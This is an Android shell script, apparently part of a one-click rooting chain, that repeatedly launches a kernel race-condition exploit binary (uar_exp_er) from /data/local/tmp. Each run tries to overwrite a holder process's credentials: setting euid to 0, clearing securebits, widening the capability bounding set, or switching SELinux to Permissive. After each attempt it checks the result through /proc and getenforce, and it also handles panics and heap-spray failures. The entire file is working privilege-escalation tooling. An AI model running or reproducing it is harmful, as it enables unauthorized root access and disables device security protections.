#!/system/bin/sh
# Fast-path gate loop. Runs one fresh race process per attempt, verifies the
# field on the holder after a SURVIVED, and repeats until it lands or the
# budget is exhausted. All checks stay on-device, so the orchestrator does not
# pay an ADB round trip per attempt.
#
# The race is markedly more reliable with the display asleep. The one-click
# and the app both sleep it around the gate; on build 53145330037100520 the
# SELinux gate needed 62 attempts asleep after losing 24/24 with early retry
# disabled.
#
# usage: bingsu_gate.sh TARGET VALUE DTOR HOLDER_PID FIELD MAX STATUS LOG [SLEEP_US] [PORT_BASE] [PLEN] [HOT] [SPIN_US] [QSKEW_NS] [DELAY_US] [MSS] [OLDCPU]
# FIELD: euid | securebits | capbnd | selinux | any
TMP=/data/local/tmp
TARGET="$1"
VALUE="$2"
DTOR="$3"
HOLDER="$4"
FIELD="$5"
MAX="$6"
STATUS="$7"
LOG="$8"
SLEEP="${9:-1000000}"
PORT="${10:-20000}"
PLEN="${11:-4096}"
HOT="${12:-620}"
SPIN="${13:-0}"
QSKEW="${14:-0}"
DELAY="${15:-80}"
MSS="${16:-0}"
OLDCPU="${17:-0}"
HLOG="$TMP/bingsu_hold.log"
SECFILE="$TMP/bingsu_securebits"
EXP="${BINGSU_EXP:-$TMP/uar_exp_er}"
BOOT=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)

# Keep every attempt inside the 16-bit port space. A caller that asks for more
# attempts than the base allows is clamped instead of wrapping into an
# unrelated port (250 attempts from the chain's 34000 base would exceed 65535).
if [ "$MAX" -gt 0 ] 2>/dev/null && [ "$PORT" -gt 0 ] 2>/dev/null; then
	if [ $((PORT + MAX * 137)) -gt 65535 ]; then
		MAX=$(( (65535 - PORT) / 137 ))
		[ "$MAX" -lt 1 ] && MAX=1
	fi
fi

: > "$STATUS"
# Never subtract a field that is already at its target: a second subtract
# would underflow the credential. Any other starting value is unknown, so
# stop instead of guessing.
case "$FIELD" in
euid)
	u=$(sed -n 's/^Uid:[[:space:]]*\([0-9]*\)[[:space:]]*\([0-9]*\).*/\2/p' "/proc/$HOLDER/status" 2>/dev/null)
	if [ "$u" = "0" ]; then
		echo "GATE_DONE ok already euid=0" > "$STATUS"
		exit 0
	fi
	if [ "$u" != "2000" ]; then
		echo "GATE_DONE unexpected euid=$u" > "$STATUS"
		exit 6
	fi
	;;
securebits)
	sb=$(cat "$SECFILE" 2>/dev/null)
	if [ "$sb" = "0" ]; then
		echo "GATE_DONE ok already securebits=0" > "$STATUS"
		exit 0
	fi
	if [ "$sb" != "47" ]; then
		echo "GATE_DONE unexpected securebits=$sb" > "$STATUS"
		exit 6
	fi
	;;
capbnd)
	b=$(sed -n 's/^CapBnd:[[:space:]]*\([0-9a-fA-F]*\).*/\1/p' "/proc/$HOLDER/status" 2>/dev/null)
	if [ "$b" = "00000000ffffffff" ] || [ "$b" = "ffffffff" ]; then
		echo "GATE_DONE ok already capbnd-full" > "$STATUS"
		exit 0
	fi
	if [ "$b" != "00000000000000c0" ] && [ "$b" != "00000000c0" ] && [ "$b" != "c0" ]; then
		echo "GATE_DONE unexpected capbnd=$b" > "$STATUS"
		exit 6
	fi
	;;
selinux)
	if [ "$(getenforce 2>/dev/null)" = "Permissive" ]; then
		echo "GATE_DONE ok already permissive" > "$STATUS"
		exit 0
	fi
	;;
esac
attempt=0
while [ "$attempt" -lt "$MAX" ]; do
	attempt=$((attempt + 1))
	if [ ! -d "/proc/$HOLDER" ]; then
		echo "GATE_DONE fail holder-gone attempt=$attempt" > "$STATUS"
		exit 2
	fi
	if [ "$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)" != "$BOOT" ]; then
		echo "GATE_DONE fail reboot attempt=$attempt" > "$STATUS"
		exit 3
	fi
	# Vary the 16-bit port per attempt: reusing one port leaves the previous
	# simultaneous-open sockets in TIME_WAIT and can wedge the next round.
	BINGSU_EARLY_RETRY="${BINGSU_EARLY_RETRY:-300}" timeout -k 2 20 "$EXP" 1 $((PORT + attempt * 137)) "$DELAY" 0 "$HOT" 0 "$PLEN" 0 "$SLEEP" \
		"$TARGET" "$VALUE" 1 0 0 "$MSS" "$QSKEW" 0 "$OLDCPU" 4 2 3 \
		0 0 0 0 0 0 0 0 0 1 0 0 "$DTOR" "$SPIN" 0 0 > "$LOG" 2>&1
	rc=$?
	if grep -q 'SURVIVED' "$LOG" 2>/dev/null; then
		# Confirm the write landed before spending an ADB round trip.
		ok=0
		case "$FIELD" in
		euid)
			u=$(sed -n 's/^Uid:[[:space:]]*\([0-9]*\)[[:space:]]*\([0-9]*\).*/\2/p' "/proc/$HOLDER/status" 2>/dev/null)
			[ "$u" = "0" ] && ok=1
			;;
		securebits)
			# The holder republishes securebits every 100 ms on change.
			# The attempt process has exited here, so one second is
			# enough to see the new value.  Never retry this field on a
			# stale read: a second subtract underflows the credential.
			n=0
			while [ "$n" -lt 12 ]; do
				if [ "$(cat "$SECFILE" 2>/dev/null)" = "0" ]; then
					ok=1
					break
				fi
				sleep 0.1
				n=$((n + 1))
			done
			;;
		capbnd)
			b=$(sed -n 's/^CapBnd:[[:space:]]*\([0-9a-fA-F]*\).*/\1/p' "/proc/$HOLDER/status" 2>/dev/null)
			[ "$b" = "00000000ffffffff" ] || [ "$b" = "ffffffff" ] && ok=1
			;;
		selinux)
			[ "$(getenforce 2>/dev/null)" = "Permissive" ] && ok=1
			;;
		any)
			ok=1
			;;
		esac
		if [ "$ok" = "1" ]; then
			echo "GATE_DONE ok attempt=$attempt" > "$STATUS"
			exit 0
		fi
		echo "GATE_DONE unverified attempt=$attempt" > "$STATUS"
		exit 6
	fi
	if [ "$rc" = "124" ] || [ "$rc" = "137" ]; then
		echo "GATE_DONE timeout attempt=$attempt rc=$rc" > "$STATUS"
		exit 5
	fi
	if grep -q -i 'panic' "$LOG" 2>/dev/null; then
		echo "GATE_DONE panic attempt=$attempt" > "$STATUS"
		exit 4
	fi
	if grep -q -E 'Cannot allocate memory|ENOMEM|Out of memory|errno=12|attach 12|SPRAY_FAIL' "$LOG" 2>/dev/null; then
		echo "GATE_DONE oom attempt=$attempt" > "$STATUS"
		exit 7
	fi
	if grep -q 'GATE none' "$LOG" 2>/dev/null; then
		echo "GATE_PROGRESS attempt=$attempt miss" > "$STATUS"
		continue
	fi
	echo "GATE_PROGRESS attempt=$attempt other rc=$rc" > "$STATUS"
done
echo "GATE_DONE fail attempts=$MAX" > "$STATUS"
exit 1
